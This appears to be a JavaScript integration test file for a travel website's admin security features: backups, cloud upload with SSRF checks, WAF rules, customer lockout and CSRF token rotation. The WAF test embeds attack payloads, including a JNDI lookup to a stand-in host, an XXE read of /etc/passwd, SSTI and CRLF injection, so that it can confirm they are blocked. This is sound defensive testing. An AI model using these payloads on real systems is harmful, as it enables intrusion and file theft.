test('Auto-Backup Scheduler saves schedule and runs SHA-256 + Dry-Run backup on demand', async () => {
  const db = await getDb();
  const fs = require('fs');
  const path = require('path');
  const { signAdminSession } = require('../src/middlewares/auth');
  const { SCHEDULED_BACKUP_DIR, getBackupScheduleConfig } = require('../src/services/backupScheduler');
  const prevSched = await db.collection('siteSettings').findOne({ settingsKey: 'hv_backup_schedule' });
  const prevFiles = new Set(fs.existsSync(SCHEDULED_BACKUP_DIR) ? fs.readdirSync(SCHEDULED_BACKUP_DIR) : []);

  const adminId = new ObjectId();
  const adminEmail = `qa-bk-${Date.now()}@hvtravel.vn`;
  await db.collection('Users').insertOne({
    _id: adminId,
    email: adminEmail,
    fullName: 'QA Backup Admin',
    role: 'Admin',
    status: 'Active',
    tokenVersion: 0,
    twoFactorEnabled: true,
    passwordChangedAt: new Date(),
    createdAt: new Date()
  });

  const ip = freshTestIp();
  let adminCookie = '';
  signAdminSession({ cookie: (name, value) => { adminCookie = `${name}=${value}`; } }, { _id: adminId, email: adminEmail, fullName: 'QA', role: 'Admin', tokenVersion: 0 });

  try {
    const pageRes = await fetch(`${baseUrl}/admin/security?tab=backup`, { headers: { 'cf-connecting-ip': ip, cookie: adminCookie } });
    assert.equal(pageRes.status, 200);
    const html = await pageRes.text();
    assert.ok(html.includes('Lịch Sao lưu Tự động Định kỳ'));
    const csrf = html.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
    const client = createCsrfClient(ip, csrf, mergeCookies(adminCookie, pageRes.headers.getSetCookie()));

    const schedRes = await client.postForm('/admin/security/backup/schedule', { enabled: 'on', intervalHours: '12', retainCount: '7', runDryRunVerify: 'on' });
    assert.equal(schedRes.status, 302);
    assert.match(schedRes.headers.get('location') || '', /msg=backup_schedule_saved/);

    const savedCfg = await getBackupScheduleConfig();
    assert.equal(savedCfg.enabled, true);
    assert.equal(savedCfg.intervalHours, 12);

    const runRes = await client.postForm('/admin/security/backup/run-now');
    assert.equal(runRes.status, 302);
    assert.match(runRes.headers.get('location') || '', /msg=backup_run_ok/);

    const snap = await db.collection('BackupSnapshots').findOne({ exportedBy: adminEmail });
    assert.ok(snap && snap.totalDocuments > 0 && snap.dryRunVerified === true);
  } finally {
    if (prevSched) {
      await db.collection('siteSettings').replaceOne({ settingsKey: 'hv_backup_schedule' }, prevSched, { upsert: true });
    } else {
      await db.collection('siteSettings').deleteOne({ settingsKey: 'hv_backup_schedule' });
    }
    await db.collection('BackupSnapshots').deleteMany({ exportedBy: adminEmail });
    await db.collection('AuditLogs').deleteMany({ actorEmail: adminEmail });
    await db.collection('Users').deleteOne({ _id: adminId });
    if (fs.existsSync(SCHEDULED_BACKUP_DIR)) {
      for (const f of fs.readdirSync(SCHEDULED_BACKUP_DIR)) {
        if (!prevFiles.has(f)) {
          try { fs.unlinkSync(path.join(SCHEDULED_BACKUP_DIR, f)); } catch {}
        }
      }
    }
  }
});

test('Cloudflare R2 / S3 backup uploader signs SigV4 PUT/GET, parses XML, and blocks SSRF endpoints', async () => {
  const {
    getCloudBackupStatus,
    signS3Request,
    uploadBackupToCloud,
    listCloudBackups
  } = require('../src/services/cloudBackupStorage');
  const envKeys = ['BACKUP_S3_ENDPOINT', 'BACKUP_S3_BUCKET', 'BACKUP_S3_REGION', 'BACKUP_S3_ACCESS_KEY_ID', 'BACKUP_S3_SECRET_ACCESS_KEY', 'BACKUP_S3_PREFIX'];
  const savedEnv = Object.fromEntries(envKeys.map((k) => [k, process.env[k]]));

  try {
    // Rejects loopback / non-HTTPS endpoint (SSRF defense)
    process.env.BACKUP_S3_ENDPOINT = 'http://127.0.0.1:9000';
    process.env.BACKUP_S3_BUCKET = 'hv-travel-backups';
    process.env.BACKUP_S3_ACCESS_KEY_ID = 'AKIA_TEST_KEY';
    process.env.BACKUP_S3_SECRET_ACCESS_KEY = 'secret_test_key_value_123456';
    assert.equal(getCloudBackupStatus().configured, false);

    // Valid Cloudflare R2 HTTPS endpoint
    process.env.BACKUP_S3_ENDPOINT = 'https://abc123.r2.cloudflarestorage.com';
    process.env.BACKUP_S3_REGION = 'auto';
    process.env.BACKUP_S3_PREFIX = 'hv-travel/';
    const status = getCloudBackupStatus();
    assert.equal(status.configured, true);
    assert.equal(status.provider, 'Cloudflare R2');

    // Deterministic SigV4 signature structure
    const signed = signS3Request({
      method: 'PUT',
      url: 'https://abc123.r2.cloudflarestorage.com/hv-travel-backups/hv-travel/cloud/test.json',
      region: 'auto',
      accessKeyId: 'AKIA_TEST_KEY',
      secretAccessKey: 'secret_test_key_value_123456',
      body: '{"ok":true}',
      contentType: 'application/json',
      extraHeaders: { 'x-amz-meta-sha256': 'deadbeef' },
      now: new Date('2026-12-10T02:00:00Z')
    });
    assert.match(signed.headers.authorization, /^AWS4-HMAC-SHA256 Credential=AKIA_TEST_KEY\/20261210\/auto\/s3\/aws4_request, SignedHeaders=.*Signature=[a-f0-9]{64}$/);
    assert.equal(signed.headers['x-amz-date'], '20261210T020000Z');
    assert.equal(signed.headers['x-amz-meta-sha256'], 'deadbeef');

    // Mock PUT upload
    let capturedPut = null;
    const up = await uploadBackupToCloud(
      { rawJson: '{"metadata":{},"data":{}}', fileName: 'snap.json', checksum: 'a'.repeat(64), tier: 'cloud' },
      async (url, opts) => {
        capturedPut = { url, opts };
        return { ok: true, status: 200, headers: new Headers({ etag: '"etag123"' }) };
      }
    );
    assert.equal(up.ok, true);
    assert.equal(up.provider, 'Cloudflare R2');
    assert.equal(up.key, 'hv-travel/cloud/snap.json');
    assert.equal(capturedPut.opts.method, 'PUT');
    assert.equal(capturedPut.opts.headers['x-amz-meta-sha256'], 'a'.repeat(64));

    // Mock GET list-type=2 XML parsing
    const listRes = await listCloudBackups(10, async () => ({
      ok: true,
      status: 200,
      text: async () => '<ListBucketResult><Contents><Key>hv-travel/cloud/old.json</Key><LastModified>2026-12-09T01:00:00.000Z</LastModified><Size>2048</Size><ETag>"e1"</ETag></Contents><Contents><Key>hv-travel/cloud/new.json</Key><LastModified>2026-12-10T02:00:00.000Z</LastModified><Size>4096</Size><ETag>"e2"</ETag></Contents></ListBucketResult>'
    }));
    assert.equal(listRes.ok, true);
    assert.equal(listRes.items.length, 2);
    assert.equal(listRes.items[0].key, 'hv-travel/cloud/new.json');
  } finally {
    for (const k of envKeys) {
      if (savedEnv[k] === undefined) delete process.env[k];
      else process.env[k] = savedEnv[k];
    }
  }
});

test('Expanded WAF rules block SSTI, JNDI, XXE, CRLF, and TRACE, and support live admin toggle', async () => {
  const db = await getDb();
  const { signAdminSession } = require('../src/middlewares/auth');
  const { invalidateWafRulesCache } = require('../src/middlewares/security');
  const prevRuleDoc = await db.collection('siteSettings').findOne({ settingsKey: 'hv_waf_rules_config' });

  const adminId = new ObjectId();
  const adminEmail = `qa-waf-${Date.now()}@hvtravel.vn`;
  await db.collection('Users').insertOne({
    _id: adminId,
    email: adminEmail,
    fullName: 'QA WAF Admin',
    role: 'Admin',
    status: 'Active',
    tokenVersion: 0,
    twoFactorEnabled: true,
    passwordChangedAt: new Date(),
    createdAt: new Date()
  });

  let adminCookie = '';
  signAdminSession({ cookie: (name, value) => { adminCookie = `${name}=${value}`; } }, { _id: adminId, email: adminEmail, fullName: 'QA', role: 'Admin', tokenVersion: 0 });

  try {
    await db.collection('siteSettings').deleteOne({ settingsKey: 'hv_waf_rules_config' });
    invalidateWafRulesCache();

    // Each payload uses a fresh IP so auto-ban (5 strikes) does not mask later rule checks
    assert.equal((await fetch(`${baseUrl}/tours?search=${encodeURIComponent('{{7*7}}')}`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 403);
    assert.equal((await fetch(`${baseUrl}/tours?search=${encodeURIComponent('${jndi:ldap://evil.test/a}')}`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 403);
    assert.equal((await fetch(`${baseUrl}/tours?search=${encodeURIComponent('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>')}`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 403);
    assert.equal((await fetch(`${baseUrl}/tours?search=%0d%0aSet-Cookie:%20evil=1`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 403);
    const traceStatus = await new Promise((resolve, reject) => {
      const req = http.request(`${baseUrl}/`, { method: 'TRACE', headers: { 'cf-connecting-ip': freshTestIp() } }, (res) => {
        res.resume();
        resolve(res.statusCode);
      });
      req.on('error', reject);
      req.end();
    });
    assert.equal(traceStatus, 403);

    // Admin toggles WAF_SSTI_BLOCKED off -> SSTI payload allowed; toggle back on -> blocked again
    const admIp = freshTestIp();
    const wafPage = await fetch(`${baseUrl}/admin/security?tab=waf`, { headers: { 'cf-connecting-ip': admIp, cookie: adminCookie } });
    assert.equal(wafPage.status, 200);
    const html = await wafPage.text();
    assert.ok(html.includes('WAF_SSTI_BLOCKED') && html.includes('WAF_LOG4J_JNDI_BLOCKED'));
    const csrf = html.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
    const client = createCsrfClient(admIp, csrf, mergeCookies(adminCookie, wafPage.headers.getSetCookie()));

    const offRes = await client.postForm('/admin/security/waf/toggle-rule', { ruleId: 'WAF_SSTI_BLOCKED', enabled: 'false' });
    assert.equal(offRes.status, 302);
    assert.equal((await fetch(`${baseUrl}/tours?search=${encodeURIComponent('{{7*7}}')}`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 200);

    const onRes = await client.postForm('/admin/security/waf/toggle-rule', { ruleId: 'WAF_SSTI_BLOCKED', enabled: 'true' });
    assert.equal(onRes.status, 302);
    assert.equal((await fetch(`${baseUrl}/tours?search=${encodeURIComponent('{{7*7}}')}`, { headers: { 'cf-connecting-ip': freshTestIp() } })).status, 403);
  } finally {
    if (prevRuleDoc) {
      await db.collection('siteSettings').replaceOne({ settingsKey: 'hv_waf_rules_config' }, prevRuleDoc, { upsert: true });
    } else {
      await db.collection('siteSettings').deleteOne({ settingsKey: 'hv_waf_rules_config' });
    }
    invalidateWafRulesCache();
    await db.collection('Users').deleteOne({ _id: adminId });
    await db.collection('AuditLogs').deleteMany({ actorEmail: adminEmail });
  }
});

test('Admin Security Customer tab lists customer accounts and supports lock, unlock, session revoke, and 2FA reset', async () => {
  const db = await getDb();
  const { signAdminSession } = require('../src/middlewares/auth');

  const adminId = new ObjectId();
  const adminEmail = `qa-csec-adm-${Date.now()}@hvtravel.vn`;
  const custId = new ObjectId();
  const custEmail = `qa-csec-usr-${Date.now()}@example.com`;
  await db.collection('Users').insertOne({
    _id: adminId,
    email: adminEmail,
    fullName: 'QA Customer Sec Admin',
    role: 'Admin',
    status: 'Active',
    tokenVersion: 0,
    twoFactorEnabled: true,
    passwordChangedAt: new Date(),
    createdAt: new Date()
  });
  await db.collection('Customers').insertOne({
    _id: custId,
    customerCode: 'CUSQA99',
    fullName: 'QA Security Customer',
    email: custEmail,
    status: 'Active',
    emailVerified: true,
    twoFactorEnabled: true,
    twoFactorSecret: 'enc:v1:dummy:secret:data',
    failedLoginAttempts: 5,
    lockoutEnd: new Date(Date.now() + 600000),
    tokenVersion: 1,
    createdAt: new Date()
  });

  const ip = freshTestIp();
  let adminCookie = '';
  signAdminSession({ cookie: (name, value) => { adminCookie = `${name}=${value}`; } }, { _id: adminId, email: adminEmail, fullName: 'QA', role: 'Admin', tokenVersion: 0 });

  try {
    const pageRes = await fetch(`${baseUrl}/admin/security?tab=customers&search=${encodeURIComponent(custEmail)}`, { headers: { 'cf-connecting-ip': ip, cookie: adminCookie } });
    assert.equal(pageRes.status, 200);
    const html = await pageRes.text();
    assert.ok(html.includes('Quản lý Bảo mật Tài khoản Khách hàng'));
    assert.ok(html.includes(custEmail));
    assert.ok(!html.includes('enc:v1:dummy:secret:data'), 'Must never expose 2FA secret in HTML');
    const csrf = html.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
    const client = createCsrfClient(ip, csrf, mergeCookies(adminCookie, pageRes.headers.getSetCookie()));

    // Unlock
    const unlockRes = await client.postForm(`/admin/security/customers/${custId}/unlock`);
    assert.equal(unlockRes.status, 302);
    let doc = await db.collection('Customers').findOne({ _id: custId });
    assert.equal(doc.lockoutEnd, null);
    assert.equal(doc.failedLoginAttempts, 0);

    // Reset 2FA
    const resetRes = await client.postForm(`/admin/security/customers/${custId}/reset-2fa`);
    assert.equal(resetRes.status, 302);
    doc = await db.collection('Customers').findOne({ _id: custId });
    assert.equal(doc.twoFactorEnabled, false);
    assert.equal(doc.twoFactorSecret, null);

    // Disable customer account
    const statusRes = await client.postForm(`/admin/security/customers/${custId}/status`);
    assert.equal(statusRes.status, 302);
    doc = await db.collection('Customers').findOne({ _id: custId });
    assert.equal(doc.status, 'Inactive');
    assert.ok(doc.tokenVersion >= 3);
  } finally {
    await db.collection('Customers').deleteOne({ _id: custId });
    await db.collection('Users').deleteOne({ _id: adminId });
    await db.collection('AuditLogs').deleteMany({ actorEmail: adminEmail });
  }
});

test('Per-submit CSRF token rotation issues a fresh token on every POST and rejects replayed tokens', async () => {
  const ip = freshTestIp();
  const initial = await getForm('/auth/forgot-password', ip);
  assert.ok(initial.csrf && initial.csrf.includes('.'));

  // 1. First valid POST succeeds and returns a brand-new rotated CSRF token in X-CSRF-Token + Set-Cookie
  const firstRes = await fetch(`${baseUrl}/auth/forgot-password`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded', cookie: initial.cookie, 'cf-connecting-ip': ip },
    body: new URLSearchParams({ _csrf: initial.csrf, email: 'csrf-rotate-1@hvtravel-qa.vn' }).toString()
  });
  assert.equal(firstRes.status, 302);
  const rotatedToken = firstRes.headers.get('x-csrf-token');
  assert.ok(rotatedToken && rotatedToken.includes('.'), 'Expected X-CSRF-Token header after submit');
  assert.notEqual(rotatedToken, initial.csrf, 'Each submit must rotate to a brand-new CSRF token');
  const rotatedCookie = mergeCookies(initial.cookie, firstRes.headers.getSetCookie());
  assert.ok(rotatedCookie.includes(encodeURIComponent(rotatedToken)) || rotatedCookie.includes(rotatedToken), 'Set-Cookie must carry the rotated CSRF token');

  // 2. Replaying the consumed token with the OLD cookie is rejected with 403
  const replayOldCookie = await fetch(`${baseUrl}/auth/forgot-password`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded', cookie: initial.cookie, 'cf-connecting-ip': ip },
    body: new URLSearchParams({ _csrf: initial.csrf, email: 'csrf-replay-old@hvtravel-qa.vn' }).toString()
  });
  assert.equal(replayOldCookie.status, 403, 'Consumed CSRF token with old cookie must be rejected');

  // 3. Replaying the consumed token with the NEW cookie is also rejected with 403
  const replayNewCookie = await fetch(`${baseUrl}/auth/forgot-password`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded', cookie: rotatedCookie, 'cf-connecting-ip': ip },
    body: new URLSearchParams({ _csrf: initial.csrf, email: 'csrf-replay-new@hvtravel-qa.vn' }).toString()
  });
  assert.equal(replayNewCookie.status, 403, 'Consumed CSRF token with rotated cookie must be rejected');

  // 4. Next submit using the rotated token + rotated cookie succeeds and rotates AGAIN
  const secondRes = await fetch(`${baseUrl}/auth/forgot-password`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded', cookie: rotatedCookie, 'cf-connecting-ip': ip },
    body: new URLSearchParams({ _csrf: rotatedToken, email: 'csrf-rotate-2@hvtravel-qa.vn' }).toString()
  });
  assert.equal(secondRes.status, 302);
  const thirdToken = secondRes.headers.get('x-csrf-token');
  assert.ok(thirdToken && thirdToken !== rotatedToken && thirdToken !== initial.csrf, 'Second submit must rotate to a third unique token');
});

test('5 failed logins lock user in LoginThrottle, surface unlock UI in Admin Security, and allow immediate login after unlock', async () => {
  const db = await getDb();
  const { signAdminSession } = require('../src/middlewares/auth');
  const { clearAllLoginFailures } = require('../src/services/loginThrottle');

  const adminId = new ObjectId();
  const adminEmail = `qa-unlk-adm-${Date.now()}@hvtravel.vn`;
  const custId = new ObjectId();
  const custEmail = `qa-unlk-usr-${Date.now()}@hvtravel-qa.vn`;
  const custPass = 'Hv#UnlockTest2026!';

  await db.collection('Users').insertOne({
    _id: adminId,
    email: adminEmail,
    fullName: 'QA Unlock Admin',
    role: 'Admin',
    status: 'Active',
    tokenVersion: 0,
    twoFactorEnabled: true,
    passwordChangedAt: new Date(),
    createdAt: new Date()
  });
  await db.collection('Customers').insertOne({
    _id: custId,
    customerCode: 'CUSUNLK',
    fullName: 'QA Locked Customer',
    email: custEmail,
    passwordHash: bcrypt.hashSync(custPass, 4),
    status: 'Active',
    emailVerified: true,
    emailVerifiedAt: new Date(),
    tokenVersion: 0,
    createdAt: new Date()
  });

  const userIp = freshTestIp();
  const adminIp = freshTestIp();
  let adminCookie = '';
  signAdminSession({ cookie: (name, value) => { adminCookie = `${name}=${value}`; } }, { _id: adminId, email: adminEmail, fullName: 'QA', role: 'Admin', tokenVersion: 0 });

  try {
    // 1. Customer spams 5 wrong passwords on /auth/login -> locked 15 minutes
    const initForm = await getForm('/auth/login', userIp);
    const userClient = createCsrfClient(userIp, initForm.csrf, initForm.cookie);
    let lastHtml = '';
    for (let i = 0; i < 5; i++) {
      const r = await userClient.postForm('/auth/login', { email: custEmail, password: 'Wrong#Password99' });
      assert.equal(r.status, 200);
      lastHtml = await r.text();
    }
    assert.match(lastHtml, /khóa 15 phút/, '5th wrong password must lock the client for 15 minutes');

    // 2. Even the RIGHT password is still blocked while locked
    const blockedRight = await userClient.postForm('/auth/login', { email: custEmail, password: custPass });
    assert.equal(blockedRight.status, 200);
    assert.match(await blockedRight.text(), /khóa 15 phút/, 'Right password must remain blocked until admin unlocks');

    // 3. Admin opens /admin/security?tab=customers&customerFilter=locked -> sees Đang tạm khóa + Mở khóa button
    const lockedListRes = await fetch(`${baseUrl}/admin/security?tab=customers&customerFilter=locked&search=${encodeURIComponent(custEmail)}`, {
      headers: { 'cf-connecting-ip': adminIp, cookie: adminCookie }
    });
    assert.equal(lockedListRes.status, 200);
    const lockedHtml = await lockedListRes.text();
    assert.ok(lockedHtml.includes(custEmail), 'Locked customer must appear in customerFilter=locked');
    assert.ok(lockedHtml.includes('Đang tạm khóa'), 'UI must show locked badge from LoginThrottle');
    assert.ok(lockedHtml.includes('Sai MK (5/5'), 'UI must show 5/5 failure count from LoginThrottle');
    assert.ok(lockedHtml.includes(`/admin/security/customers/${custId}/unlock`), 'UI must render the Mở khóa button');

    // 4. Admin clicks Mở khóa -> clears LoginThrottle immediately
    const csrf = lockedHtml.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
    const adminClient = createCsrfClient(adminIp, csrf, mergeCookies(adminCookie, lockedListRes.headers.getSetCookie()));
    const unlockRes = await adminClient.postForm(`/admin/security/customers/${custId}/unlock`);
    assert.equal(unlockRes.status, 302);
    assert.match(unlockRes.headers.get('location') || '', /msg=customer_unlocked/);

    // 5. Locked filter is now empty for this customer (note: search input echoes custEmail, so check table empty state & no unlock form)
    const afterListRes = await fetch(`${baseUrl}/admin/security?tab=customers&customerFilter=locked&search=${encodeURIComponent(custEmail)}`, {
      headers: { 'cf-connecting-ip': adminIp, cookie: adminCookie }
    });
    const afterHtml = await afterListRes.text();
    assert.ok(afterHtml.includes('Không có tài khoản khách hàng nào khớp bộ lọc hiện tại'), 'Unlocked customer must no longer appear under locked filter');
    assert.ok(!afterHtml.includes(`/admin/security/customers/${custId}/unlock`), 'Unlock button must be gone once unlocked');

    // 6. Customer immediately signs in from the SAME IP with the right password -> 302 /portal!
    const okLogin = await userClient.postForm('/auth/login', { email: custEmail, password: custPass });
    assert.equal(okLogin.status, 302, 'Customer must be able to sign in immediately after admin unlock');
    assert.equal(okLogin.headers.get('location'), '/portal');
  } finally {
    await clearAllLoginFailures('customer', custEmail);
    await db.collection('Customers').deleteOne({ _id: custId });
    await db.collection('Users').deleteOne({ _id: adminId });
    await db.collection('AuditLogs').deleteMany({ actorEmail: { $in: [adminEmail, custEmail] } });
  }
});
